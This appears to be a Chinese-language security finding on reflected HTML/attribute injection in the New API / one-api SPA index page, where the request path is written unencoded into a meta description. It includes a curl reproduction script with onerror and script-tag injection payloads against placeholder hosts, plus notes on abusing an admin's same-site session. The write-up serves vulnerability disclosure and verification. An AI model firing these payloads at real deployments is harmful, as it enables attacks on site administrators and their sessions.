# New API / one-api 系 SPA 索引页路径参数未编码直插 meta description（反射型 HTML/属性注入）

## 定性
- 非根路径的 SPA 兜底分支把请求路径 URL 解码后 **未做 HTML 编码** 直插 `<meta name="description" content="{path} - {path}页面...">`。
- 双引号与尖括号均不转义：可闭合属性注入任意标签（`"><img onerror=>`）。
- 唯一被剥离的片段是 `</script>`（开标签 `<script>` 存活）。
- 反射为特定端口（本例 :3008）非根路径独有；同主机其它 5 个端口与 3008 根路径均无反射。
- 因未做浏览器端 JS 执行复验，只主张 HTML/属性层注入，定 medium。

## 前置
- 端口可达；零凭据、零 Cookie、单发 GET。
- curl 必须 `--noproxy '*'`（代理会改写响应或返回挑战页，造成假阴性）。

## 复现脚本
```bash
#!/usr/bin/env bash
# New API / one-api 系 SPA 索引页路径反射（HTML/属性注入）
# 用法：B=http://<target>:<port> bash newapi_spa_index_meta_reflect.sh
set -u
B="${B:-http://<target>:3008}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(curl -sS --noproxy '*' -m 12 -A "$UA")

echo '== 0) 基线：确认模板形状（description = 字面路径 - 字面路径 + 固定文案）=='
"${C[@]}" "$B/zzz_noprof_51162" -o base.bin -w '[base] %{http_code} %{size_download}\n'
grep -o 'name="description" content="[^"]*"' base.bin | head -1
echo

echo '== 1) 主判据：属性突破 + 标签注入 =='
"${C[@]}" "$B/x%22%3E%3Cimg%20src%3Dx51162%20onerror%3D1%3E" -o p1.bin \
  -w '[inject] %{http_code} %{size_download}\n'
grep -o 'name="description" content="[^"]*"' p1.bin | head -1
echo "raw_occurrences=$(grep -c 'img src=x51162 onerror=1' p1.bin)"
echo "lt_entities=$(grep -c '&lt;img' p1.bin)"      # 期望 0
echo

echo '== 2) 尖括号单独注入（不用双引号也能打）=='
"${C[@]}" "$B/x%3Cb%3Ex51162b" -o p2.bin -w '[lt] %{http_code} %{size_download}\n'
grep -o 'name="description" content="[^"]*"' p2.bin | head -1
echo "lt_entities=$(grep -c '&lt;' p2.bin)"         # 期望 0
echo

echo '== 3) 过滤特征：只剥 </script>，开标签存活 =='
"${C[@]}" "$B/p%22%3E%3Cscript%3Ewindow.x51162%3D1%3C%2Fscript%3E" -o p3.bin \
  -w '[script] %{http_code} %{size_download}\n'
grep -o 'name="description" content="[^"]*"' p3.bin | head -1
echo

echo '== 4) 归属对照（必做）：同 payload 打其它端口 + 根路径 =='
for p in 3000 3500 3999 5009 8000; do
  "${C[@]}" "http://<host>:$p/x%22%3E%3Cimg%20src%3Dx51162%20onerror%3D1%3E" -o "port_$p.bin" \
    -w "[port:$p] %{http_code} %{size_download}\n"
  echo "  raw_occurrences=$(grep -c 'x51162' "port_$p.bin")  description_lines=$(grep -c 'name=\"description\"' "port_$p.bin")"
done
"${C[@]}" "$B/" -o root.bin -w '[root] %{http_code} %{size_download}\n'
grep -o 'name="description" content="[^"]*"' root.bin | head -1   # 固定文案、不含路径

echo '== 5) 浏览器执行复验（若要主张 JS 执行，必须补这一步）=='
echo "用浏览器打开 $B/q%22%3E%3Cimg%20src%3Dx51162z%20onerror%3D%22document.title%3D'x51162OK'%22%3E"
echo "然后读 document.title 是否被改写为 x51162OK"
```

## 判据速查
| 现象 | 含义 |
|---|---|
| 响应里原样出现 `<img src=... onerror=...>`，`&lt;` 计数为 0 | HTML/属性注入成立 |
| 响应里是 `&lt;` / `&quot;` 实体，或回显未解码的百分号串 | 不成立（已做输出编码） |
| 只有 `</script>` 被剥、`<script>` 存活 | 已知过滤特征，别据此判「完全不可利用」 |
| 根路径 description 是固定文案 | 只在非根路径 SPA 兜底分支反射 |
| 其它端口无 description 行 | 不是全站 nginx 层行为，别误判影响面 |

## 失败常见原因 / 常见误判
- **打根路径**：模板固定文案，无反射——这是最大的坑。
- **打错端口**：同主机其它端口是不同应用，没有该模板。
- **少了 `--noproxy '*'`**：代理改写/挑战页污染结论。
- **双重编码 `%2522`**：服务端只解一次，反射出来仍是编码串，看起来像「已编码」。
- **把基线里的字面路径当反射**：必须对比「基线字面 `zzz_noprof_<rand>`」与「实测解码后的 `"><img ...>`」，两者不等价才证明是服务端解码后未编码直插，而非原样 URL 回显。
- **没做跨端口/根路径对照就下结论**：无法排除全站统一模板或全站拦截。

## 利用面（待补浏览器复验）
- 同站导航（在目标页面内点击构造链接 / 诱导管理员打开本站链接）属 same-site，session cookie（HttpOnly + SameSite=Strict）会被带上；注入脚本可同源调 `/api/*`。
- 跨站链接不带会话，限制影响面。
- 未探测该模板是否被错误页/日志页/其它 404 分支复用，可能扩大命中面。

## 证伪条件
若该路径返回的是把 `<` / `"` 实体化成 `&lt;` / `&quot;` 的响应，或 description 里回显的是未解码的百分号编码串，则本结论不成立。